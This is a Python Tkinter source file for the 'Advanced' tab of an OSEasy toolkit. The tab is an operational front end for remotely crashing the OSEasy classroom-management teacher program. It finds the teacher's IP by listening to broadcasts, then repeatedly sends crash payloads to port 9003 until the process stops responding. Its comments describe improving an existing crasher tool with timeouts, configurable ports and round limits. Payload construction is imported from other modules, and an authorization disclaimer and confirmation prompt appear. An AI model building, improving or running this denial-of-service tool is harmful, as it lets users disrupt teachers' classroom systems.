# -*- coding: utf-8 -*-
"""「高级」页：目前只有「远程崩溃教师端」，后续的高级工具都往这里放。

崩溃逻辑严格按 `oseasycrasher.exe`（见 features/crash/engine.py 的对照表）。
界面上把原版藏起来的东西都摆出来了：每轮的两次 recv 结果、路径明文、
累计字节、判定过程；同时把原版的坑（无超时、随机不重取、IP 不校验、
端口写死、只能无限打）都补上了。
"""
from __future__ import annotations

import time
import tkinter as tk
from tkinter import filedialog, ttk

from oseasy_toolkit.app.gui.teacher_picker import TeacherIpPicker
from oseasy_toolkit.app.gui.widgets import LogPanel
from oseasy_toolkit.domain import crashpayload as CP
from oseasy_toolkit.features.crash import CrashEngine, CrashOptions


def _ts():
    return time.strftime("%Y%m%d-%H%M%S")


class AdvancedTab(ttk.Frame):
    """高级工具集合。"""

    def __init__(self, parent, app):
        ttk.Frame.__init__(self, parent, padding=6)
        self.app = app
        self.engine = None
        self._running = False
        self._rounds = 0
        self._bytes = 0

        left = ttk.Frame(self)
        left.grid(row=0, column=0, sticky="nsew", padx=(0, 6))

        # ---------------- 目标
        target = ttk.LabelFrame(left, text="目标", padding=6)
        target.grid(row=0, column=0, sticky="we")
        self.picker = TeacherIpPicker(target, app, on_log=self._log)
        self.picker.grid(row=0, column=0, sticky="we")

        port_row = ttk.Frame(target)
        port_row.grid(row=1, column=0, sticky="we", pady=(6, 0))
        ttk.Label(port_row, text="端口").pack(side="left")
        self.v_port = tk.StringVar(value=str(CP.DEFAULT_PORT))
        ttk.Entry(port_row, textvariable=self.v_port, width=8).pack(side="left", padx=(6, 0))
        ttk.Label(port_row, text="（原版写死 9003，这里可改）",
                  foreground="#666666").pack(side="left", padx=(6, 0))

        # ---------------- 参数
        params = ttk.LabelFrame(left, text="参数", padding=6)
        params.grid(row=1, column=0, sticky="we", pady=(6, 0))
        self.v_connect = tk.StringVar(value="3")
        self.v_recv = tk.StringVar(value="2")
        self.v_rounds = tk.StringVar(value="0")
        self.v_seconds = tk.StringVar(value="0")
        self.v_gap = tk.StringVar(value="0")
        for row, (label, var, hint) in enumerate((
                ("连接超时(秒)", self.v_connect, "原版没有，跟随系统约 21 秒"),
                ("接收超时(秒)", self.v_recv, "原版没有，会把程序永久卡住"),
                ("轮次上限", self.v_rounds, "0 = 不限，直到判定崩溃"),
                ("时长上限(秒)", self.v_seconds, "0 = 不限"),
                ("轮间隔(秒)", self.v_gap, "0 = 连打"))):
            ttk.Label(params, text=label).grid(row=row, column=0, sticky="w", pady=1)
            ttk.Entry(params, textvariable=var, width=8).grid(
                row=row, column=1, sticky="w", padx=6, pady=1)
            ttk.Label(params, text=hint, foreground="#666666").grid(
                row=row, column=2, sticky="w", pady=1)
        self.v_second = tk.BooleanVar(value=True)
        ttk.Checkbutton(params, text="发送第二包（188 字节十六进制伪 JPEG 文本）",
                        variable=self.v_second).grid(
            row=5, column=0, columnspan=3, sticky="w", pady=(4, 0))

        # ---------------- 操作
        actions = ttk.LabelFrame(left, text="操作", padding=6)
        actions.grid(row=2, column=0, sticky="we", pady=(6, 0))
        self.btn_start = ttk.Button(actions, text="开始崩溃", command=self.start)
        self.btn_start.pack(side="left")
        self.btn_stop = ttk.Button(actions, text="停止", command=self.stop, state="disabled")
        self.btn_stop.pack(side="left", padx=4)
        ttk.Button(actions, text="预览载荷", command=self.preview).pack(side="left")

        # ---------------- 状态
        status = ttk.LabelFrame(left, text="状态", padding=6)
        status.grid(row=3, column=0, sticky="we", pady=(6, 0))
        self.v_st_round = tk.StringVar(value="轮次 0")
        self.v_st_recv = tk.StringVar(value="最近一轮：（未开始）")
        self.v_st_verdict = tk.StringVar(value="判定：（未开始）")
        self.v_st_total = tk.StringVar(value="累计：0 字节，耗时 0.0 秒")
        for i, var in enumerate((self.v_st_round, self.v_st_recv,
                                self.v_st_verdict, self.v_st_total)):
            ttk.Label(status, textvariable=var, justify="left").grid(
                row=i, column=0, sticky="w")

        # ---------------- 日志
        right = ttk.LabelFrame(self, text="日志", padding=4)
        right.grid(row=0, column=1, sticky="nsew")
        self.log = LogPanel(right, height=26)
        self.log.pack(fill="both", expand=True)
        bar = ttk.Frame(right)
        bar.pack(fill="x", pady=(2, 0))
        ttk.Button(bar, text="清空", command=self.log.clear).pack(side="right")
        ttk.Button(bar, text="保存", command=self.save_log).pack(side="right", padx=4)

        ttk.Label(left,
                  text="崩溃逻辑与 oseasycrasher.exe 一致：每轮造一条随机路径转成十六进制发送，\n"
                       "再发 188 字节第二包；只有两次都收不到回包才「重连探测」，重连失败才判崩溃。\n"
                       "已去掉原版的坑：随机每轮重取、收发都有超时、IP 校验、端口可改、\n"
                       "可设轮次/时长上限、每轮状态可见。\n"
                       "判定成功说明教师端已无响应，通常要重启教师端；\n"
                       "只在自有或已获授权的设备上使用。",
                  foreground="#666666", justify="left").grid(
            row=4, column=0, sticky="w", pady=(8, 0))

        self.columnconfigure(1, weight=1)
        self.rowconfigure(0, weight=1)

        self.log.log("就绪。目标 IP 可以手填，也可以点「自动获取」听 7777 广播。", "info")

    # ------------------------------------------------------------ 日志
    def _log(self, text, tag="info"):
        try:
            self.log.log(text, tag)
        except tk.TclError:
            pass

    def _save(self, lines):
        for text, tag in lines:
            self._log(text, tag)

    def save_log(self):
        default = "advanced_%s.log" % _ts()
        path = filedialog.asksaveasfilename(parent=self, title="保存日志",
                                           initialfile=default,
                                           defaultextension=".log")
        if not path:
            return
        try:
            with open(path, "w", encoding="utf-8") as fh:
                fh.write(self.log.dump())
        except OSError as exc:
            self._log("保存失败：%s" % exc, "err")
            return
        self._log("日志已保存到 %s" % path, "done")

    # ------------------------------------------------------------ 预览
    def preview(self):
        """只造一轮载荷并展示，不连接目标（不产生任何流量）。"""
        round_data = CP.build_round()
        self._log("预览（未发送）：", "head")
        for line in CP.describe_round(round_data).splitlines():
            self._log("  " + line, "info")
        hex_text = round_data["hex_text"]
        self._log("  第一包前 48 字符：%s…" % hex_text[:48], "dim")
        self._log("  第一包后 24 字符：…%s" % hex_text[-24:], "dim")
        self._log("  第二包（188 字符，固定）：%s…%s"
                  % (CP.JPEG_HEX[:24], CP.JPEG_HEX[-12:]), "dim")
        self._log("  说明：上线的是十六进制文本本身，不是解码后的二进制。", "warn")

    # ------------------------------------------------------------ 运行
    def _crash_options(self):
        opts = CrashOptions(
            host=self.picker.get(),
            port=self.v_port.get().strip() or CP.DEFAULT_PORT,
            connect_timeout=self.v_connect.get().strip() or 3,
            recv_timeout=self.v_recv.get().strip() or 2,
            max_rounds=self.v_rounds.get().strip() or 0,
            max_seconds=self.v_seconds.get().strip() or 0,
            round_gap=self.v_gap.get().strip() or 0,
            second_packet=self.v_second.get())
        return opts.validated()

    def start(self):
        if self._running:
            return
        try:
            opts = self._crash_options()
        except ValueError as exc:
            self._log(str(exc), "err")
            return
        if not self.app.confirm(
                "将向 %s:%d 连续发送崩溃载荷。\n\n"
                "判定成功意味着教师端进程已无响应，通常需要重启教师端。\n"
                "请确认目标是你自有或已获授权的设备。\n\n确定开始？"
                % (opts.host, opts.port)):
            return

        self._rounds = 0
        self._bytes = 0
        self._running = True
        self._set_running(True)
        self.v_st_round.set("轮次 0")
        self.v_st_recv.set("最近一轮：（等待第一轮）")
        self.v_st_verdict.set("判定：（进行中）")
        self._log("=" * 56, "head")
        self.engine = CrashEngine(opts, on_event=self._on_engine_event)
        self._log("开始 → %s:%d" % (opts.host, opts.port), "head")
        self.app.bg.submit(self.engine.run,
                           on_done=self._finished, on_error=self._failed)

    def _on_engine_event(self, kind, data):
        """引擎在后台线程里回调，统一搬到主线程再碰 Tk。"""
        self.app.bg.post(lambda k=kind, d=data: self._handle(k, d))

    def _handle(self, kind, data):
        if kind == "log":
            text, tag = data
            self._log(text, tag)
            return
        if kind == "round":
            self._rounds = data["index"]
            self._bytes += data["first_bytes"] + (data["second_bytes"]
                                                  if self.v_second.get() else 0)
            self.v_st_round.set("轮次 %d" % data["index"])
            self.v_st_recv.set("最近一轮：r1=%s，r2=%s（%.2fs）"
                               % (data["r1_text"], data["r2_text"], data["cost"]))
            self._log("#%d 路径 %s" % (data["index"], data["path"]), "dim")
            self._log("#%d 首包 %d 字节 / 次包 %d 字节；r1=%s，r2=%s；耗时 %.2fs"
                      % (data["index"], data["first_bytes"], data["second_bytes"],
                         data["r1_text"], data["r2_text"], data["cost"]), "info")
            return
        if kind == "verdict":
            state = data.get("state")
            self.v_st_verdict.set("判定：%s" % data.get("text"))
            tag = {"crashed": "done", "alive": "warn",
                   "connect_failed": "err"}.get(state, "info")
            self._log("[判定] %s" % data.get("text"), tag)
            return
        if kind == "done":
            self.v_st_total.set("累计：%d 字节，耗时 %.1f 秒，轮次 %d，探测 %d 次"
                                % (data.get("sent_bytes", 0), data.get("elapsed", 0.0),
                                   data.get("rounds", 0), data.get("probes", 0)))
            return

    def _finished(self, stats):
        self._running = False
        self._set_running(False)
        if stats:
            self.v_st_total.set("累计：%d 字节，耗时 %.1f 秒，轮次 %d，探测 %d 次"
                                % (stats.get("sent_bytes", 0), stats.get("elapsed", 0.0),
                                   stats.get("rounds", 0), stats.get("probes", 0)))
        self._log("结束（%s）" % (stats or {}).get("verdict", "unknown"), "head")

    def _failed(self, exc):
        self._running = False
        self._set_running(False)
        self._log("引擎异常：%s" % exc, "err")
        self.v_st_verdict.set("判定：内部错误")

    def stop(self):
        if self.engine is not None and self._running:
            self._log("正在停止…（当前连接收工后立即退出）", "warn")
            self.engine.stop()

    def _set_running(self, running):
        self.btn_start.configure(state="disabled" if running else "normal")
        self.btn_stop.configure(state="normal" if running else "disabled")

    # ------------------------------------------------------------ 生命周期
    def shutdown(self):
        if self.engine is not None:
            try:
                self.engine.stop()
            except Exception:
                pass
        self._running = False
        try:
            self.picker.shutdown()
        except Exception:
            pass
        try:
            self._set_running(False)
        except tk.TclError:
            pass
